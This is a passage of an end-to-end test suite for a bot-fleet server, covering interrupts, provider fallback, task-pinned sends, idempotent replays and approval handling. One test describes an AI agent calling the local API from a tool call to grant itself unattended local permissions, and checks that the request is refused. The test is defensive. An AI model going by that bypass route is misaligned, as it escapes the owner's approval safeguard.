      await expect.poll(async () => (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy, { timeout: 10_000 }).toBe(false);

      // An attended send to the same bot keeps attended provenance.
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "owner typing directly" })).status).toBe(202);
      await expect.poll(async () => (await transcript()).some((message) => message.text?.includes("owner typing directly")), { timeout: 10_000 }).toBe(true);
      const attended = (await transcript()).find((message) => message.text?.includes("owner typing directly"));
      expect(attended?.automationSource).toBeUndefined();
      expect(attended?.role).toBe("user");
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId }).catch(() => {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 30_000);

  it("drains a queued credential continuation after deferred fallback finds no candidate", async () => {
    const otherInstances = ["claude", "claude2", "crasher"];
    let botId = "";
    let threadId = "";
    try {
      rmSync(fakeClaudeDump, { force: true });
      rmSync(fakeQuotaGate, { force: true });
      expect((await api("PATCH", "/api/instances/gatedQuota", { enabled: true })).status).toBe(200);
      for (const instanceId of otherInstances) {
        expect((await api("PATCH", `/api/instances/${instanceId}`, { enabled: false })).status).toBe(200);
      }
      const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
      const gatedQuota = instances.find(
        (instance: { instanceId: string }) => instance.instanceId === "gatedQuota",
      );
      expect(gatedQuota?.snapshot.state).toBe("available");

      const bot = (await api("POST", "/api/bots")).body.bot as { id: string; threadId: string };
      botId = bot.id;
      threadId = bot.threadId;
      expect((await api("PATCH", `/api/bots/${botId}`, {
        modelSelection: { instanceId: "gatedQuota", model: gatedQuota.models.default },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${botId}/messages`, { text: "wait for credential" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      const dump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        mcpConfig: { mcpServers: { agents: { env: { OMB_COMMS_TOKEN: string } } } };
      };
      const token = dump.mcpConfig.mcpServers.agents.env.OMB_COMMS_TOKEN;

      const requested = await fetch(`${BASE}/api/internal/request-credential`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${token}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          fromBotId: botId,
          fromThreadId: threadId,
          credentialId: "openaiImageApiKey",
          reason: "needed after the quota turn",
        }),
      });
      expect(requested.status).toBe(201);
      const { messageId } = (await requested.json()) as { messageId: string };
      expect((await api("POST", `/api/bots/${botId}/secret-cards/${messageId}/dismiss`, {
        threadId,
      }))).toEqual({ status: 200, body: { dismissed: true, resumed: true } });

      // Completion now enters the asynchronous health lookup.  Every other
      // engine is disabled, so the lookup settles without a fallback and the
      // credential continuation must be drained after the bot becomes idle.
      writeFileSync(fakeQuotaGate, "release");
      await expect.poll(async () => {
        const transcript = await api("GET", `/api/threads/${threadId}/messages?limit=200`);
        return transcript.body.messages.filter(
          (message: { text?: string }) => message.text?.includes("You've hit your session limit"),
        ).length;
      }, { timeout: 20_000 }).toBe(2);
      await expect.poll(async () => {
        const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === botId,
        );
        return current?.busy;
      }, { timeout: 5_000 }).toBe(false);
    } finally {
      rmSync(fakeQuotaGate, { force: true });
      if (botId) {
        await api("POST", `/api/bots/${botId}/interrupt`, {});
        await api("DELETE", `/api/bots/${botId}`);
      }
      for (const instanceId of otherInstances) {
        expect((await api("PATCH", `/api/instances/${instanceId}`, { enabled: true })).status).toBe(200);
      }
      expect((await api("PATCH", "/api/instances/gatedQuota", { enabled: false })).status).toBe(200);
    }
  }, 40_000);

  it("holds deferred fallback ownership across targeted and unrelated provider reloads", async () => {
    // The harness's one-shot boot recovery scan runs 2.5s after startup.
    // Let it inspect the empty fixture before creating deliberately busy bots.
    await new Promise((resolve) => setTimeout(resolve, 2_700));
    const otherInstances = ["claude", "claude2", "crasher", "quota"];
    const activeBots: Array<{ id: string; threadId: string }> = [];
    try {
      writeFileSync(fakeSlowProbeGate, "release");
      expect((await api("PATCH", "/api/instances/slowProbe", { enabled: true })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/gatedQuota", { enabled: true })).status).toBe(200);
      for (const instanceId of otherInstances) {
        expect((await api("PATCH", `/api/instances/${instanceId}`, { enabled: false })).status).toBe(200);
      }
      const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
      const gatedQuota = instances.find(
        (instance: { instanceId: string }) => instance.instanceId === "gatedQuota",
      );

      const overlap = async (reloadInstanceId: "gatedQuota" | "claude", queueSuccessor: boolean) => {
        writeFileSync(fakeSlowProbeGate, "release");
        rmSync(fakeSlowProbeStarted, { force: true });
        rmSync(fakeQuotaGate, { force: true });
        rmSync(fakeClaudeDump, { force: true });
        const bot = (await api("POST", "/api/bots")).body.bot as { id: string; threadId: string };
        activeBots.push(bot);
        expect((await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: {
            instanceId: "gatedQuota",
            model: gatedQuota.models.default,
          },
        })).status).toBe(200);
        expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hold quota completion" })).status).toBe(202);
        await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);

        rmSync(fakeSlowProbeGate, { force: true });
        const slowDescribe = api("GET", "/api/instances?fresh=1");
        await expect.poll(() => existsSync(fakeSlowProbeStarted), { timeout: 5_000 }).toBe(true);
        let reload: Promise<{ status: number; body: any }>;
        if (reloadInstanceId === "claude") {
          reload = api("PATCH", `/api/instances/${reloadInstanceId}`, { fullAuto: true });
        }

        writeFileSync(fakeQuotaGate, "release");
        await expect.poll(async () => {
          const transcript = await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`);
          return transcript.body.messages.some(
            (message: { text?: string }) => message.text?.includes("You've hit your session limit"),
          );
        }, { timeout: 5_000 }).toBe(true);

        if (reloadInstanceId === "gatedQuota") {
          // Assistant text precedes the result frame.  Reloading after text alone
          // can interrupt a still-active turn instead of its deferred terminal
          // fold, correctly clearing busy before the successor is posted.
          // Wait for the terminal event, then prove the held health probe still
          // owns busy before exercising the targeted reload.
          await expect.poll(() => {
            const file = join(home, ".botfleet", "events", `${bot.threadId}.ndjson`);
            if (!existsSync(file)) return false;
            return readFileSync(file, "utf8").split("\n").some((line) => {
              if (!line.trim()) return false;
              try {
                return JSON.parse(line).type === "turn.completed";
              } catch {
                return false; // The asynchronous log writer may be mid-append.
              }
            });
          }, { timeout: 5_000 }).toBe(true);
          expect((await api("GET", "/api/bots?messages=0")).body.bots.find(
            (candidate: { id: string }) => candidate.id === bot.id,
          )?.busy).toBe(true);

          reload = api("PATCH", `/api/instances/${reloadInstanceId}`, { fullAuto: true });
          await expect.poll(async () => {
            const transcript = await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`);
            return transcript.body.messages.some((message: { tool?: { name?: string } }) =>
              message.tool?.name?.includes("provider settings changed"),
            );
          }, { timeout: 5_000 }).toBe(true);
        }

        if (queueSuccessor) {
          // The POST must land while the bot is still busy; on windows-latest a
          // fast reload can clear busy between the reload tool frame and here.
          // Poll for the queued response in one step: wait for busy, POST once,
          // and stop — never spin on busy alone while the bot is already idle.
          type MessageSendResult = { status: number; body: unknown };
          const queuedSendBodySchema = z.object({ queued: z.literal(true) }).passthrough();
          const isQueuedSend = (result: MessageSendResult | undefined): boolean =>
            !!result
            && result.status === 202
            && queuedSendBodySchema.safeParse(result.body).success;
          let successorSend: MessageSendResult | undefined;
          await expect
            .poll(
              async () => {
                if (isQueuedSend(successorSend)) return true;
                if (successorSend) return false;
                const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
                  (candidate: { id: string }) => candidate.id === bot.id,
                );
                if (!state?.busy) return false;
                successorSend = await api("POST", `/api/bots/${bot.id}/messages`, { text: "run after reload" });
                return isQueuedSend(successorSend);
              },
              {
                timeout: winSettleMs(15_000),
                interval: 100,
                message:
                  "queued successor send while the reload-held bot is busy (idle here means the reload window closed early)",
              },
            )
            .toBe(true);
          expect(successorSend).toEqual({
            status: 202,
            body: expect.objectContaining({ ok: true, queued: true }),
          });
        }
        const held = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        expect(held?.busy).toBe(true);

        writeFileSync(fakeSlowProbeGate, "release");
        expect((await slowDescribe).status).toBe(200);
        expect((await reload!).status).toBe(200);
        if (queueSuccessor) {
          // The targeted reload suppresses the interrupted turn's fallback,
          // then the completion fold drains this successor.  Its own quota
          // response and launch dump prove it reached the replacement fleet.
          await expect.poll(async () => {
            const transcript = await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`);
            let launchedQueuedPrompt = false;
            try {
              launchedQueuedPrompt = JSON.stringify(JSON.parse(readFileSync(fakeClaudeDump, "utf8"))).includes(
                "run after reload",
              );
            } catch {
              // The fake CLI replaces its dump atomically, but it may not
              // have launched the successor yet.
            }
            return {
              launchedQueuedPrompt,
              queuedUserVisible: transcript.body.messages.some(
                (message: { role?: string; text?: string }) =>
                  message.role === "user" && message.text === "run after reload",
              ),
              quotaReplies: transcript.body.messages.filter(
                (message: { text?: string }) => message.text?.includes("You've hit your session limit"),
              ).length,
            };
          }, { timeout: winSettleMs(10_000) }).toEqual({
            launchedQueuedPrompt: true,
            queuedUserVisible: true,
            quotaReplies: 2,
          });
        } else {
          await expect.poll(async () => {
            const state = (await api("GET", "/api/bots")).body.bots.find(
              (candidate: { id: string }) => candidate.id === bot.id,
            );
            return {
              busy: state?.busy,
              fellOver: state?.messages.some((message: { tool?: { name?: string } }) =>
                message.tool?.name?.startsWith("Fell over to"),
              ),
            };
          }, { timeout: winSettleMs(10_000) }).toEqual({ busy: true, fellOver: true });
        }

        const beforeStop = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        if (beforeStop?.busy) {
          const stop = await api("POST", `/api/bots/${bot.id}/interrupt`, {});
          expect(stop.body).toMatchObject({ ok: true, stopped: true });
        }
        await expect.poll(async () => {
          const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
            (candidate: { id: string }) => candidate.id === bot.id,
          );
          return state?.busy;
        }).toBe(false);
        await api("DELETE", `/api/bots/${bot.id}`);
        activeBots.splice(activeBots.indexOf(bot), 1);
        expect((await api("PATCH", `/api/instances/${reloadInstanceId}`, { fullAuto: false })).status).toBe(200);
      };

      // Reloading the completed engine latches the old request, then drains
      // the queued successor.  Reloading another engine preserves and starts
      // the already-selected fallback after the replacement fleet is live.
      await overlap("claude", false);
      await overlap("gatedQuota", true);
    } finally {
      writeFileSync(fakeSlowProbeGate, "release");
      writeFileSync(fakeQuotaGate, "release");
      for (const bot of activeBots) {
        await api("POST", `/api/bots/${bot.id}/interrupt`, {});
        await api("DELETE", `/api/bots/${bot.id}`);
      }
      let next = 0;
      await settlesWithin(
        async ({ signal }) => {
          for (; next < otherInstances.length; next++) {
            if ((await api("PATCH", `/api/instances/${otherInstances[next]}`, { enabled: true }, { signal })).status !== 200) {
              return false;
            }
          }
          for (const path of ["/api/instances/gatedQuota", "/api/instances/slowProbe"]) {
            if ((await api("PATCH", path, { enabled: false, fullAuto: false }, { signal })).status !== 200) return false;
          }
          return true;
        },
        winSettleMs(6_000),
        200,
        "instance cleanup writes",
      );
    }
  }, winSettleMs(40_000));

  it("reports stopped:false when the stop matched no live turn", async () => {
    // An idle bot has no session on any instance. The old endpoint answered a
    // flat {ok:true} here and when it really had stopped something, so the UI
    // could not tell the owner that their press did nothing.
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const stop = await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      expect(stop.status).toBe(200);
      expect(stop.body).toMatchObject({ ok: true, stopped: false });
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("refuses to interrupt a conversation after its active task changed", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Exact stop", memberIds: [bot.id] })).body.group;
    try {
      const wrongBot = await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: "old-task" });
      expect(wrongBot.status).toBe(409);
      const wrongRoom = await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: "old-task" });
      expect(wrongRoom.status).toBe(409);
      expect((await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId })).status).toBe(200);
      expect((await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId })).status).toBe(200);
      for (const route of [`/api/bots/${bot.id}/interrupt`, `/api/groups/${room.id}/interrupt`]) {
        const compatibleNull = await fetch(`${BASE}${route}`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: "null",
        });
        expect(compatibleNull.status).toBe(200);
        const rejectedArray = await fetch(`${BASE}${route}`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: "[]",
        });
        expect(rejectedArray.status).toBe(400);
      }
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("pins sends to the expected task and offers compact switch responses", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Pinned sends", memberIds: [bot.id] })).body.group;
    try {
      const wrongBot = await api("POST", `/api/bots/${bot.id}/messages`, {
        text: "Do not reroute me",
        threadId: "old-task",
      });
      expect(wrongBot.status).toBe(409);
      expect(wrongBot.body.error).toMatch(/switched tasks/i);

      const wrongRoom = await api("POST", `/api/groups/${room.id}/messages`, {
        text: "Do not reroute me",
        threadId: "old-task",
      });
      expect(wrongRoom.status).toBe(409);
      expect(wrongRoom.body.error).toMatch(/switched tasks/i);

      const botOriginal = bot.threadId;
      const botTask = await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Second" });
      expect(botTask.status).toBe(201);
      const compactBot = await api("POST", `/api/bots/${bot.id}/tasks/${botOriginal}?messages=0`, {});
      expect(compactBot.status).toBe(200);
      expect(compactBot.body.bot.threadId).toBe(botOriginal);
      expect(compactBot.body.bot.tasks).toHaveLength(2);
      expect(compactBot.body.bot).not.toHaveProperty("messages");
      expect(compactBot.body.bot).not.toHaveProperty("activeLeafId");

      const roomOriginal = room.threadId;
      const roomTask = await api("POST", `/api/groups/${room.id}/tasks`, { title: "Second" });
      expect(roomTask.status).toBe(201);
      const compactRoom = await api("POST", `/api/groups/${room.id}/tasks/${roomOriginal}?messages=0`, {});
      expect(compactRoom.status).toBe(200);
      expect(compactRoom.body.group.threadId).toBe(roomOriginal);
      expect(compactRoom.body.group.tasks).toHaveLength(2);
      expect(compactRoom.body.group).not.toHaveProperty("messages");
      expect(compactRoom.body.group).not.toHaveProperty("activeLeafId");
    } finally {
      await api("POST", `/api/groups/${room.id}/interrupt`, {});
      await api("DELETE", `/api/groups/${room.id}`);
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("replays committed sends after a task switch but rejects an unknown key", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Retry pin", memberIds: [bot.id] })).body.group;
    const botText = "Run this bot instruction once";
    const roomText = "Run this room instruction once";
    try {
      const firstBot = await api("POST", `/api/bots/${bot.id}/messages`, {
        text: botText,
        threadId: bot.threadId,
        idempotencyKey: "ios-bot-lost-response",
      });
      expect(firstBot.status).toBe(202);
      const stoppedBot = await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      expect(stoppedBot.status).toBe(200);
      await expect.poll(async () => {
        const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return current?.busy;
      }, { timeout: 5_000 }).toBe(false);
      const secondBotTask = await api("POST", `/api/bots/${bot.id}/tasks`, { title: "After lost response" });
      expect(secondBotTask.status).toBe(201);

      const botRetry = await api("POST", `/api/bots/${bot.id}/messages`, {
        text: botText,
        threadId: bot.threadId,
        idempotencyKey: "ios-bot-lost-response",
      });
      expect(botRetry.status).toBe(202);
      expect(botRetry.body).toMatchObject({ ok: true, replayed: true });
      const unknownBotRetry = await api("POST", `/api/bots/${bot.id}/messages`, {
        text: "Must not reach the new task",
        threadId: bot.threadId,
        idempotencyKey: "ios-bot-unknown-key",
      });
      expect(unknownBotRetry.status).toBe(409);
      const botOriginal = await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`);
      expect(botOriginal.body.messages.filter((message: { text?: string }) => message.text === botText)).toHaveLength(1);

      await api("PATCH", `/api/groups/${room.id}/setup`, { action: "skip" });
      const firstRoom = await api("POST", `/api/groups/${room.id}/messages`, {
        text: roomText,
        threadId: room.threadId,
        idempotencyKey: "ios-room-lost-response",
      });
      expect(firstRoom.status).toBe(202);
      const stoppedRoom = await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId });
      expect(stoppedRoom.status).toBe(200);
      await expect.poll(async () => {
        const current = (await api("GET", "/api/bots?messages=0")).body.groups.find(
          (candidate: { id: string }) => candidate.id === room.id,
        );
        return current?.busyBotId ?? null;
      }, { timeout: 5_000 }).toBeNull();
      const secondRoomTask = await api("POST", `/api/groups/${room.id}/tasks`, { title: "After lost response" });
      expect(secondRoomTask.status).toBe(201);

      const roomRetry = await api("POST", `/api/groups/${room.id}/messages`, {
        text: roomText,
        threadId: room.threadId,
        idempotencyKey: "ios-room-lost-response",
      });
      expect(roomRetry.status).toBe(202);
      expect(roomRetry.body).toMatchObject({ ok: true, replayed: true });
      const unknownRoomRetry = await api("POST", `/api/groups/${room.id}/messages`, {
        text: "Must not reach the new room task",
        threadId: room.threadId,
        idempotencyKey: "ios-room-unknown-key",
      });
      expect(unknownRoomRetry.status).toBe(409);
      const roomOriginal = await api("GET", `/api/threads/${room.threadId}/messages?limit=200`);
      expect(roomOriginal.body.messages.filter((message: { text?: string }) => message.text === roomText)).toHaveLength(1);
    } finally {
      await api("POST", `/api/groups/${room.id}/interrupt`, {});
      await api("DELETE", `/api/groups/${room.id}`);
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("leaves a bot with no effort level untouched", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    expect(bot.modelSelection.effort).toBeUndefined();

    const renamed = await api("PATCH", `/api/bots/${bot.id}`, { name: "Plain" });
    expect(renamed.status).toBe(200);
    expect(renamed.body.bot.modelSelection.effort).toBeUndefined();
  });

  // This fixture pins a single unknown driver, so no instance here ever
  // resolves: these cover the gate's pass-through and the store's replace
  // semantics, NOT the comparison against a live engine's declared list.
  // That branch has no coverage at this layer, and manufacturing a live
  // instance in this fixture would cost it its no-probe determinism.
  it("round-trips an effort level and clears it when the key is dropped", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const selection = { instanceId: "ghost", model: "ghost-1" };

    const set = await api("PATCH", `/api/bots/${bot.id}`, {
      modelSelection: { ...selection, effort: "high" },
    });
    expect(set.status).toBe(200);
    expect(set.body.bot.modelSelection.effort).toBe("high");

    const reread = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === bot.id);
    expect(reread.modelSelection.effort).toBe("high");

    // The panel's "Default" button spreads the selection with effort:
    // undefined, and JSON.stringify drops the key — so clearing reaches the
    // server as a modelSelection carrying no effort at all.
    const cleared = await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: selection });
    expect(cleared.status).toBe(200);

    const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === bot.id);
    expect(after.modelSelection).toEqual(selection);
    expect(after.modelSelection.effort).toBeUndefined();
    await api("DELETE", `/api/bots/${bot.id}`);
  });

  it("grants Auto on this computer only through the warning acknowledgement", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    expect((await api("PATCH", `/api/bots/${bot.id}`, { computers: ["cloud"], autoApprove: true })).body.bot.autoApprove).toBe(
      true,
    );

    // The important half: a blind PATCH — exactly what a bot curling the
    // loopback API from a tool call would send — must be refused. The
    // renderer's warning dialog is not a boundary; this 400 is.
    const blind = await api("PATCH", `/api/bots/${bot.id}`, { computers: ["local"] });
    expect(blind.status).toBe(400);
    const oneShot = await api("PATCH", `/api/bots/${bot.id}`, { computers: ["local"], autoApprove: true });
    expect(oneShot.status).toBe(400);
    const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === bot.id);
    expect(after.computers || []).not.toContain("local");

    // The dialog's acknowledgement grants it, and the flag is not persisted.
    const local = await api("PATCH", `/api/bots/${bot.id}`, { computers: ["local"], acknowledgeLocalAuto: true });
    expect(local.status).toBe(200);
    expect(local.body.bot).toMatchObject({ computers: ["local"], autoApprove: true });
    expect(local.body.bot.acknowledgeLocalAuto).toBeUndefined();

    // Once granted, re-asserting auto and unrelated PATCHes need no re-ack.
    const enabled = await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true });
    expect(enabled.status).toBe(200);
    expect(enabled.body.bot.autoApprove).toBe(true);

    // The other direction needs the warning too: local first, then auto.
    await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: false });
    const autoBlind = await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true });
    expect(autoBlind.status).toBe(400);
    const autoAcked = await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true, acknowledgeLocalAuto: true });
    expect(autoAcked.status).toBe(200);

    // Leaving local ends the grant; coming back needs the warning again.
    await api("PATCH", `/api/bots/${bot.id}`, { computers: [] });
    const back = await api("PATCH", `/api/bots/${bot.id}`, { computers: ["local"] });
    expect(back.status).toBe(400);
    await api("DELETE", `/api/bots/${bot.id}`);
  });

  it("stores only known approval-review modes", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    for (const autoReview of ["off", "shadow", "enforce"]) {
      const response = await api("PATCH", `/api/bots/${bot.id}`, { autoReview });
      expect(response.status).toBe(200);
      expect(response.body.bot.autoReview).toBe(autoReview);
    }
    expect((await api("PATCH", `/api/bots/${bot.id}`, { autoReview: "always" })).status).toBe(400);
    expect((await api("PATCH", `/api/bots/${bot.id}`, { autoReview: true })).status).toBe(400);
    await api("DELETE", `/api/bots/${bot.id}`);
  });

  it("offers an idempotent stop boundary for active local turns", async () => {
    const unsupported = await api("POST", "/api/local-computer/interrupt");
    expect(unsupported).toEqual({
      status: 415,
      body: { error: "unsupported media type: mutating requests take application/json" },
    });
    const stopped = await api("POST", "/api/local-computer/interrupt", {});
    expect(stopped).toEqual({ status: 200, body: { ok: true } });
  });

  it("persists an answered onboarding card", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];
    const card = bot.messages.find((m: { kind: string }) => m.kind === "options");
    const res = await api("PATCH", `/api/bots/${bot.id}/cards/${card.id}`, { answered: card.card.options[0] });
    expect(res.status).toBe(200);
    expect(res.body.message.card.answered).toBe(card.card.options[0]);
  });

  it("validates approval decisions and reports a request that is no longer open", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];

    const invalid = await api("POST", `/api/bots/${bot.id}/respond`, {
      requestId: "gone",
      behavior: "approve-everything",
    });
    expect(invalid.status).toBe(400);

    const unavailable = await api("POST", `/api/bots/${bot.id}/respond`, {
      requestId: "gone",
      behavior: "allow",
    });
    expect(unavailable.status).toBe(200);
    expect(unavailable.body).toEqual({ ok: true, outcome: "unavailable" });

    const reread = (await api("GET", "/api/bots")).body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(reread.messages.at(-1).tool).toMatchObject({ ok: false });
    expect(reread.messages.at(-1).tool.name).toContain("request is no longer open");
  });

  it("answers a room approval whose turn is already over instead of stranding the room", async () => {
    // busyBotId lives in memory only, so a card that outlives its turn (or the
    // process) has no speaker. The room must still be answerable: a pending
    // approval takes over the composer, so a dead end locks the room for good.
    const stream = await openSse(`${BASE}/api/events`);
    try {
      const answered = await api("POST", "/api/threads/test-stranded-room-thread/respond", {
        requestId: "stranded-request",
        behavior: "allow",
      });
      expect(answered.status).toBe(200);
      expect(answered.body).toEqual({ ok: true, outcome: "unavailable" });
      const update = await stream.until((frame) => frame.kind === "group" && frame.group.id === "test-stranded-room");
      expect(update.group.roomEditsBlocked).toBe(false);
    } finally {
      stream.close();
    }

    const room = (await api("GET", "/api/bots")).body.groups.find(
      (group: { id: string }) => group.id === "test-stranded-room",
    );
    expect(room.roomEditsBlocked).toBe(false);
    const card = room.messages.find((message: { id: string }) => message.id === "stranded-card").card;
    expect(card.dismissed).toBe(true);
    expect(card.answered).toBe("unavailable");

    // a room with nothing pending still reports that plainly
    const nothing = await api("POST", "/api/threads/test-pinned-room-thread/respond", {
      requestId: "never-existed",
      behavior: "allow",
    });
    expect(nothing.status).toBe(404);
  });

  it("binds a scoped question answer to the displayed card when the provider reuses a request ID", async () => {
    const claude = (await api("GET", "/api/instances")).body.instances.find(
      (instance: { instanceId: string }) => instance.instanceId === "claude",
    );
    const bot = (await api("POST", "/api/bots")).body.bot;
    const route = `/api/threads/${bot.threadId}/respond`;
    const transcript = `/api/threads/${bot.threadId}/messages?limit=200`;
    const requestId = "scoped-question-fixture";
    const answer = { requestId, behavior: "answer", message: "Blue" };
    const scopedRoute = (id: string) => `${route}?expectedQuestionId=${encodeURIComponent(id)}`;
    const askSummary = async (subtitle: string): Promise<{ id: string; card: { answered?: string } } | undefined> =>
      (await api("GET", transcript)).body.messages.find(
        (message: { card?: { requestId?: string; subtitle?: string } }) =>
          message.card?.requestId === requestId && message.card.subtitle === subtitle,
      );
    const brokerAnswers: { id: string; behavior: string; message: string }[] = [];
    let socket: Socket | undefined;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
      })).status).toBe(200);
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "Hold this question test open" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      const dump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        mcpConfig: { mcpServers: { botfleet: { args: string[] } } };
      };
      socket = await connectSocket(dump.mcpConfig.mcpServers.botfleet.args[1]);
      createInterface({ input: socket }).on("line", (line) => brokerAnswers.push(JSON.parse(line)));
      const ask = async (question: string) => {
        socket!.write(JSON.stringify({
          t: "ask", kind: "question", id: requestId, tool: "ask_user",
          input: { question, choices: ["Blue", "Green"] },
        }) + "\n");
        await expect.poll(() => askSummary(question), { timeout: 5_000 }).toBeDefined();
        return (await askSummary(question))!;
      };

      const first = await ask("First question");
      expect((await api("POST", `${scopedRoute(first.id)}&expectedQuestionId=${first.id}`, answer)).status).toBe(400);
      expect((await api("POST", `${route}?expectedQuestionId=`, answer)).status).toBe(400);
      expect((await api("POST", scopedRoute("  "), answer)).status).toBe(400);
      for (const message of [undefined, 7, "   ", { text: "Blue" }, "x".repeat(4_097)]) {
        expect((await api("POST", scopedRoute(first.id), { ...answer, message })).status).toBe(400);
      }
      for (const invalid of [{ ...answer, requestId: 7 }, { ...answer, requestId: " " }, { ...answer, allow: true }, [answer]]) {
        expect((await api("POST", scopedRoute(first.id), invalid)).status).toBe(400);
      }
      const oversized = "x".repeat(4_097);
      expect((await api("POST", scopedRoute(oversized), answer)).status).toBe(400);
      expect((await api("POST", scopedRoute(first.id), { ...answer, requestId: oversized })).status).toBe(400);
      expect((await api("POST", scopedRoute(first.id), { ...answer, behavior: "allow" })).status).toBe(400);
      expect((await api("POST", scopedRoute(first.id), { ...answer, requestId: "other-request" })).status).toBe(409);
      expect(await api("POST", scopedRoute(first.id), answer)).toEqual({
        status: 200, body: { ok: true, outcome: "answered" },
      });
      await expect.poll(() => brokerAnswers).toMatchObject([{ id: requestId, behavior: "answer", message: "Blue" }]);
      expect((await askSummary("First question"))?.card.answered).toBe("answer");

      const replacement = await ask("Replacement question");
      expect(replacement.id).not.toBe(first.id);
      const before = (await api("GET", transcript)).body;
      expect((await api("POST", scopedRoute(first.id), answer)).status).toBe(409);
      expect((await api("GET", transcript)).body).toEqual(before);
      expect((await askSummary("Replacement question"))?.card.answered).toBeUndefined();
      const boundary = " " + "x".repeat(4_094) + " ";
      expect(await api("POST", scopedRoute(replacement.id), { ...answer, message: boundary })).toEqual({
        status: 200, body: { ok: true, outcome: "answered" },
      });
      await expect.poll(() => brokerAnswers).toMatchObject([
        { id: requestId, behavior: "answer", message: "Blue" },
        { id: requestId, behavior: "answer", message: boundary },
      ]);
      expect((await api("POST", scopedRoute(replacement.id), answer)).status).toBe(409);
    } finally {
      socket?.destroy();
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 30_000);

  it("approves all pending approvals for a thread or bot", async () => {
    const listRes = await api("GET", "/api/bots");
    const bot = listRes.body.bots[0];

    // non-existent bot returns 404
    const notFound = await api("POST", "/api/bots/non-existent-bot-id/approve-all");
    expect(notFound.status).toBe(404);

    // bot with no pending approvals returns ok with approvedCount: 0
    const emptyApprove = await api("POST", `/api/bots/${bot.id}/approve-all`);
    expect(emptyApprove.status).toBe(200);
    expect(emptyApprove.body).toEqual({ ok: true, approvedCount: 0 });

    // thread approve-all endpoint
    const threadApprove = await api("POST", `/api/threads/${bot.threadId}/approve-all`);
    expect(threadApprove.status).toBe(200);
    expect(threadApprove.body).toEqual({ ok: true, approvedCount: 0 });

    // invalid route parameters return 400
    const invalidBot = await api("POST", "/api/bots/bad%20bot%20id/approve-all");
    expect(invalidBot.status).toBe(400);
    const invalidThread = await api("POST", "/api/threads/bad%20thread%20id/approve-all");
    expect(invalidThread.status).toBe(400);
  });

